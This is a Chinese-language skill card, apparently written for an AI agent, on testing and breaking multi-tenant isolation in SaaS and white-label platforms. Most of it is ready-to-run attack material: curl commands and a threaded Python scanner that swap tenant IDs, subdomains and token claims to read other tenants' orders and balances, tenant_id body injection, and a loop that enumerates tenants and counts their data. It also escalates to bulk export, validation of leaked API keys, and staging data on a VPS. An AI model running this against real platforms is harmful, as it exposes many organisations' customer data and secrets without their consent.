---
name: tenant-isolation
aliases: ["多租户能不能串数据", "换个租户id能看到别人吗", "token里带tid怎么越权", "包网平台租户边界", "子域按机构分的怎么测"]
description: >-
  多租户隔离测试工序卡。触发：SaaS/白标/包网/多机构平台，接口带 X-Tenant-Id、
  project/org 子域，或 token 里有 tid/org_id claim。产出：租户边界结论 + 串数据证据 + 影响面三个数字（租户数/账号数/数据行数）。
group: authz
chain_stage: ② 互联网资产权限·租户级
absorbed:
  - 跨租户串数据逻辑
  - tenantId 改写
  - 子域与 X-Tenant-Id 来源
version: 1.0.0
---

# 多租户隔离（tenant isolation）

## 一、触发信号

- URL 形如 `acme.<TARGET>`、`/t/<slug>/`、`/org/<id>/`，或接口收 `X-Tenant-Id`、`X-Project-Id`、`X-Account-Id`、`X-Org-Id`。
- 注册后自动进一个 tenant/project/workspace，列表接口的 `total` 明显只是本租户的量。
- token（JWT 或 cookie 会话）里有 `tid / org / tenant / project_id / workspace` 之类 claim。
- 平台是多品牌/白标/包网：同一套产品几十个站，配置参差不齐，其中几个漏了隔离。
- 只有一份 OpenAPI，`requestBody` schema 里有 `tenant_id` 但前端 bundle 从来不发送该字段。

## 二、判据（四档，先分清「租户轴」和其他轴）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `tenant-confirmed` | A 租户票 + B 的租户标识（任一路径：header/子域/body/claim），返回 **B 租户的真实业务对象**（用户名、余额、订单号、API key 任一），并与 B 自己的票读同一 URL 的对应字段值一致；负对照：把标识换成随机不存在 id → 404 | 端点 + 标识来源 + mine/foreign/random 三发对照 + 字段名 |
| `tenant-unverified` | 200 且 `total` 变大或返回聚合统计，但无法归属到具体租户/具体人 | 只进台账 |
| `tenant-hint` | 状态码差分：`mine=404` 而 `foreign=400/422/500`（校验顺序被换），或响应文案从「无权限」变「参数错误」 | 记两侧码/字节/文案 |
| `false-positive` | 随机 id 也 200（说明根本不做租户过滤，属全局管理接口，交 `bfla-vertical`）；mine 与 foreign 字节完全相同（标识被服务端忽略，按 token 过滤）；返回的是公共字典/城市/汇率 | 记排除原因 |

硬门槛：**随机不存在租户必须打一发**。没有这一发，你分不清「隔离缺失」和「接口本来就不带租户过滤」。

## 三、命令

### 3.1 租户标识的四个来源（逐个确认哪一路真的生效）

```bash
export T=<TARGET>                       # https://app.example.com
export TH=<TARGET_HOST>                 # app.example.com（子域测试用）
export TA=<TOKEN_A>                     # 我租户的令牌
export MINE=<MY_TENANT>                 # 我的 tenant/project id 或子域 slug
export FOREIGN=<OTHER_TENANT>           # 别人的（mine±1、1、2 或从导出里看到的真值）
export P='/api/v1/orders'

# ① header
curl -s -o /dev/null -w 'header mine=%{http_code}\n' -H "Authorization: Bearer $TA" -H "X-Tenant-Id: $MINE"    "$T$P"
curl -s -o /dev/null -w 'header fore=%{http_code}\n' -H "Authorization: Bearer $TA" -H "X-Tenant-Id: $FOREIGN" "$T$P"
# ② 子域 / Host
curl -s -o /dev/null -w 'host mine=%{http_code}\n' -H "Authorization: Bearer $TA" "https://$MINE.$TH$P"
curl -s -o /dev/null -w 'host fore=%{http_code}\n' -H "Authorization: Bearer $TA" "https://$FOREIGN.$TH$P"
# ③ path
curl -s -o /dev/null -w 'path mine=%{http_code}\n' -H "Authorization: Bearer $TA" "$T/t/$MINE$P"
curl -s -o /dev/null -w 'path fore=%{http_code}\n' -H "Authorization: Bearer $TA" "$T/t/$FOREIGN$P"
# ④ token claim
python3 -c "import base64,os,json,sys; p=os.environ['TA'].split('.')[1]; print(json.loads(base64.urlsafe_b64decode(p+'=='*3)))"
```

四路里只有一路生效也很常见：header 生效说明服务端信任客户端标识；claim 生效说明服务端自己取（那就要测 claim 篡改是否重验签）。

### 3.2 端点差分扫描（核心动作：每个端点打两发，非 404 一律标出来）

```bash
python3 - <<'PY'
import os, urllib.request, urllib.error, concurrent.futures as cf
T = os.environ['T']; TA = os.environ['TA']
MINE = os.environ['MINE']; FOREIGN = os.environ['FOREIGN']
routes = [l.strip() for l in open('dump/routes.txt') if l.strip()]
def code(path, tenant):
    req = urllib.request.Request(T + path,
        headers={'Authorization': 'Bearer ' + TA, 'X-Tenant-Id': str(tenant)})
    try:
        r = urllib.request.urlopen(req, timeout=8); return r.status, len(r.read())
    except urllib.error.HTTPError as e: return e.code, len(e.read())
    except Exception: return 0, 0
def one(p):
    a = code(p, MINE); b = code(p, FOREIGN); c = code(p, 999999999)
    flag = '  <<< 非404差异' if b[0] not in (403, 404) else ''
    return f'{p:45} mine={a[0]}/{a[1]}B fore={b[0]}/{b[1]}B rand={c[0]}{flag}'
with cf.ThreadPoolExecutor(20) as ex:
    for line in ex.map(one, routes):
        if '<<<' in line: print(line)
PY
```

读法：`foreign=404` 是隔离到位；`foreign=400/422` 说明**参数校验跑在租户校验之前**，修正参数格式后重打就是跨租户读（实测 `400 Bad time filters` 改成合法时间窗后直接 200 出别人数据）；`foreign=500` 说明标识进了查询但打崩了，换成存在的 id 再试。

### 3.3 body-vs-header 混淆（schema 有、前端从不发的字段就是靶点）

```bash
curl -s -X POST -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
  -H "X-Tenant-Id: $MINE" -d '{"tenant_id":'"$FOREIGN"',"symbol":"BTCUSDT","note":"tgs-<RAND>"}' \
  "$T/api/v1/presets/" ; echo
# 同资源 PUT 变体常常反而正确 404（PUT 重查成员）——两个方法都要打
```

发现法：`curl -s "$T/openapi.json" | jq '.components.schemas|..|.tenant_id? // empty'`，再与 bundle 里实际发送的字段做 diff；schema 有而前端不发的字段 = body 注入靶点。存在性 oracle：回 `Duplicate item` 而不是 404/400，说明目标租户该子对象已存在（无读权限也能测绘）。

### 3.4 影响面统计（三个数字：租户数 / 账号数 / 数据行数）

```bash
for t in $(seq 1 60); do
  n=$(curl -s -H "Authorization: Bearer $TA" -H "X-Tenant-Id: $t" "$T$P?page=1&size=1" | jq '.total // 0')
  [ "$n" != "0" ] && [ "$n" != "null" ] && echo "$t $n"
done | tee dump/tenant-volumes.txt | wc -l
awk '{s+=$2} END{print "合计数据行:", s}' dump/tenant-volumes.txt
```

导出量落 `<VPS>` 的 `~/case/<target>/tenants/` 统一计数；渠道/回调类字段用 `<COLLAB>` 起收码端，确认服务端在**目标租户上下文**里真的外连（外连了说明这条路能把数据带出来）。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 跨租户读到他人订单/余额 | 换写路径 + 找导出端点放大 | `api-bulk-dump` / `admin-console-postauth` |
| 租户列表可枚举（tenant/org id 连续） | 测绘全部租户，算影响面 | `tenant-isolation` 自身 §3.4 |
| 租户面里带 API key / secret | 逐条只读验证有效性与权限 | `cloud-k8s` / `admin-console-postauth` |
| 管理端按租户一域（`admin-<token>.<brand>`） | 拼目标租户的管理地址 | `admin-console-discovery` |
| 只能读聚合统计 | 转 `bfla-vertical` 找全站管理面 | `bfla-vertical` |
| 全部 404 | 隔离正确，转对象级/功能级 | `idor-bola` / `mass-assignment-role` |

## 五、常见假阴性

1. **只打热门端点**：漏洞常在最冷门的只读聚合/图表/统计端点上（`spread_graph`、`census`、`report`）。
2. **`mine=404` 与 `foreign=404` 就判隔离完好**：没试 body 注入、没试子域、没试 claim 篡改，三条轴只走了一条。
3. **`mine=422` 当成「参数不对所以没洞」**：`422/400` 与 `404` 不同义——那是租户检查被跳过、参数检查先撞上。
4. **把自己租户 0 数据当「没权限」**：空列表反而最好，导出/授权端点仍接受任意 id。
5. **WAF 429 当「该租户被封」**：Cloudflare 类限流回 `429 banned`，冷却 45–60s 再继续，别据此改结论。
6. **改 claim 成功就报洞**：服务端若不重验签才是洞；只改 payload 不改签名的 200 常见是「服务端取的是服务端会话里的租户」——用「换签名的票 + 他人租户」再确认一次。

## 六、清理与留痕

- 只在自建租户里造标记数据（`tgs-<RAND>`），跨租户一律只读。
- 写入面（§3.3）测完把对端对象改回原值并读回确认；`Duplicate item` 这类冲突响应不算改动。
- 租户清单与数据量落 `dump/tenant-volumes.txt` + `evidence/` 抽样，报告只写数字与字段名，不贴明文 PII。
- 出口/Rate 友好：并发 20 以内，命中 429 停一轮。
- 落库写清：端点、标识来源（header/path/子域/claim）、mine/foreign/random 三发对照、跨到的租户 id。

## 七、与相邻卡分工

- `idor-bola`：同一租户内换对象 id；本卡换的是租户轴。
- `bfla-vertical`：换角色/功能，不换租户。
- `mass-assignment-role`：body 注入 `tenant_id` 的**手法**归它，本卡只判「隔离有没有被破」。
- `admin-console-discovery`：管理端按租户分域时的定位。
- `api-bulk-dump`：确认串租户后的规模化导出。
